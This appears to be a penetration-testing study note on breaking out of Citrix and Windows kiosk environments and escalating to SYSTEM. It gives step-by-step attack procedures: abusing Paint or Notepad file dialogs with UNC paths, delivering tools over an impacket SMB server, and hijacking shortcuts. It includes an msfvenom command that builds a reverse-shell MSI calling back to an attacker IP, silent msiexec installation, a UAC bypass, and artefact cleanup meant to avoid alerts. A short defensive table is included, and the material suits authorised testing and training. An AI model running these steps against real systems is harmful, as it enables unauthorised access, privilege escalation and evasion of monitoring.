# 19 — Citrix & Kiosk Breakout
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** You are trapped in a restricted environment (Citrix, AWS AppStream, CyberArk PSM, or Windows Kiosk) with no Start Menu access to `cmd.exe` or `powershell.exe`.
>
> **FLOW:** DIALOG BOX → UNC PATH / SMB SHARE → TOOL EXECUTION → PRIVILEGE ESCALATION
>
> **PRIMARY CHECKS:** Paint/Notepad "Open" dialogs, `\\127.0.0.1\c$`, `AlwaysInstallElevated`, `Explorer++`
>
> **GOAL:** Escape the restricted shell by abusing application file dialogs to execute arbitrary binaries or scripts, then escalate to SYSTEM.

---

## 🎯 OBJECTIVE

Bypass group policy and environmental restrictions by leveraging the inherent trust applications place in file interaction dialogs. Use UNC paths to access local admin shares or attacker-controlled SMB shares to deliver and execute breakout tools, followed by standard Windows privilege escalation techniques.

---

# 🔎 01 — DISCOVERY

## Environment Assessment

```cmd
# Check for restricted environment indicators:
# - Missing cmd.exe/powershell.exe in PATH or Start Menu
# - File Explorer blocked from accessing C:\Windows\System32
# - Group Policy preventing registry editor (regedit.exe)
```

## Dialog Box Identification

Identify any pre-approved application that features a file interaction dialog:
- **MS Paint:** File > Open / Save As
- **Notepad:** File > Open
- **Word/Excel:** File > Open / Print
- **Browsers:** File > Open File (if menu is enabled)

> [!CHECK]  
> **Look for:**
> - Ability to type directly into the "File name" path box.
> - Ability to change "File Type" to "All Files (*.*)".
> - Network access (can the dialog resolve `\\127.0.0.1` or external IPs?).

---

# 🧭 02 — DECISION TREE

```text
                     RESTRICTED ENVIRONMENT
                          │
                          ▼
                 Open Approved App (e.g., Paint)
                          │
                          ▼
                 Trigger File Dialog (Open/Save)
                          │
                          ▼
                 Can you type a UNC path?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Access \\127.0.0.1\c$  Try Shortcut Hijacking
              or Attacker SMB         (.lnk / .bat modification)
                    │                       │
                    ▼                       ▼
              Deliver Breakout Tool    Execute Payload
              (Explorer++, pwn.exe)         │
                    │                       ▼
                    ▼                 CMD / PS Access
              Execute Tool
                    │
                    ▼
              Check Privesc Vectors
              (AlwaysInstallElevated?)
                    │
                   YES
                    │
                    ▼
              Generate MSI (PowerUp)
              → Create Admin User
              → UAC Bypass
              → SYSTEM Access
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Dialog Box & UNC Path Bypass

> [!WHEN]  
> You have a file dialog but cannot browse freely.

### EXPLOIT
1. Open **MS Paint** (or Notepad).
2. Click **File > Open**.
3. In the "File name" box, type: `\\127.0.0.1\c$\Users\<Username>\Downloads`
4. Change "File Type" dropdown to **All Files (*.*)**.
5. Press **Enter**.

> [!SUCCESS]  
> You now have unrestricted directory browsing access to the local C: drive, bypassing File Explorer restrictions.

---

## Attack Vector 2 — SMB Share Tool Delivery

> [!WHEN]  
> You need to execute a custom binary or alternative file manager (like `Explorer++`).

### CHECK (Attack Machine)
```bash
# Start an anonymous SMB server
impacket-smbserver.py -smb2support share $(pwd)
```

### EXPLOIT (Target)
1. Open the file dialog in the restricted app.
2. Type the UNC path: `\\172.16.5.200\share`
3. Change "File Type" to **All Files (*.*)**.
4. Right-click `Explorer++.exe` (or a custom `pwn.exe` that calls `cmd.exe`) and select **Open**.

> [!TIP]  
> `Explorer++` is highly effective because it is portable, requires no installation, and completely bypasses Group Policy folder restrictions.

---

## Attack Vector 3 — Shortcut & Script Hijacking

> [!WHEN]  
> You can create or modify files in a permitted directory (e.g., Desktop or Documents).

### EXPLOIT (Batch File)
1. Create a new text file: `evil.txt`
2. Rename it to: `evil.bat`
3. Edit content to: `cmd.exe` or `powershell.exe`
4. Double-click to execute.

### EXPLOIT (Shortcut Modification)
1. Find an existing, permitted shortcut on the Desktop.
2. Right-click > **Properties**.
3. Change the **Target** field to: `C:\Windows\System32\cmd.exe`
4. Click **OK** and double-click the shortcut.

---

## Attack Vector 4 — Privilege Escalation (AlwaysInstallElevated)

> [!WHEN]  
> You have achieved command execution but are still a standard user, and need SYSTEM.

### CHECK
```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Both must return 0x1
```

### EXPLOIT
```powershell
# 1. On Attack Machine: Generate malicious MSI
msfvenom -p windows/x64/shell_reverse_tcp LHOST=172.16.5.25 LPORT=4444 -f msi > pwn.msi
# OR use PowerUp:
# Write-UserAddMSI (Creates UserAdd.msi to add a local admin)

# 2. Transfer pwn.msi to target via SMB share (Vector 2)

# 3. Execute MSI silently on target
msiexec /quiet /qn /i C:\path\to\pwn.msi
```

### NEXT: UAC Bypass
If the new user is an Administrator but still faces UAC prompts:
```powershell
# Use a UAC bypass script (e.g., Bypass-UAC.ps1)
Import-Module .\Bypass-UAC.ps1
Bypass-UAC -Method UacMethodSysprep
```

---

# 🧪 04 — VERIFICATION

After breakout and escalation:

```cmd
# Verify command execution
whoami

# Verify privilege level
whoami /priv
whoami /groups

# Access restricted areas
dir C:\Users\Administrator\Desktop
```

> [!SUCCESS]  
> You have escaped the kiosk/Citrix environment and achieved elevated privileges.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Kiosk environments are often monitored. Clean up artifacts to avoid triggering alerts for the next user.

### Action
```cmd
# Delete delivered tools
del C:\Users\Public\Explorer++.exe
del C:\Users\Public\pwn.msi

# Restore modified shortcuts to their original Target paths
# Remove created user accounts (if applicable)
net user backdoor /delete
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
CITRIX / KIOSK BREAKOUT
│
├── Identify App with File Dialog (Paint, Notepad)
├── Abuse "File Name" box with UNC Path (\\127.0.0.1\c$)
├── Deliver Payload via SMB Share (Explorer++, pwn.exe)
├── Execute Payload → Gain CMD/PS
├── Check AlwaysInstallElevated
└── Deploy Malicious MSI → UAC Bypass → SYSTEM
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command / Action|
|---|---|
|Start SMB Server|`impacket-smbserver.py -smb2support share $(pwd)`|
|UNC Path Bypass|Type `\\127.0.0.1\c$\Users\` in dialog "File name" box|
|Alternative File Mgr|`Explorer++.exe` or `Q-Dir.exe`|
|Alternative Reg Edit|`SmallRegistryEditor.exe` or `Simpleregedit.exe`|
|Check AIE Policy|`reg query HKLM\...\Installer /v AlwaysInstallElevated`|
|Create Admin MSI|PowerUp: `Write-UserAddMSI`|
|Execute MSI|`msiexec /quiet /qn /i pwn.msi`|
|UAC Bypass|`Bypass-UAC -Method UacMethodSysprep`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Dialog Box Abuse|Unusual process file access patterns|Disable "File > Open" menus in kiosk apps|
|UNC Path Execution|SMB traffic to localhost or external IPs|Block outbound/inbound SMB from kiosk VLANs|
|Alternative Tools|Execution of `Explorer++.exe`, etc.|Application Allowlisting (AppLocker/WDAC)|
|AlwaysInstallElevated|MSI execution by non-admin users|Disable policy via GPO; Audit registry|
|UAC Bypass|Event ID 4688 (sysprep.exe spawned oddly)|Enforce "Always notify" UAC; Monitor Sysprep|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Restrictions are only as strong as their weakest trusted application.** A kiosk may block `cmd.exe`, but it cannot function if it blocks the "Open" dialog of its own permitted applications. Abuse that trust to bridge the gap to the underlying OS.

> [!TLDR]  
> **1. Find Dialog Box → 2. Type UNC Path (`\\127.0.0.1\c$`) → 3. Execute Breakout Tool (Explorer++) → 4. Privesc (AIE MSI) → 5. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

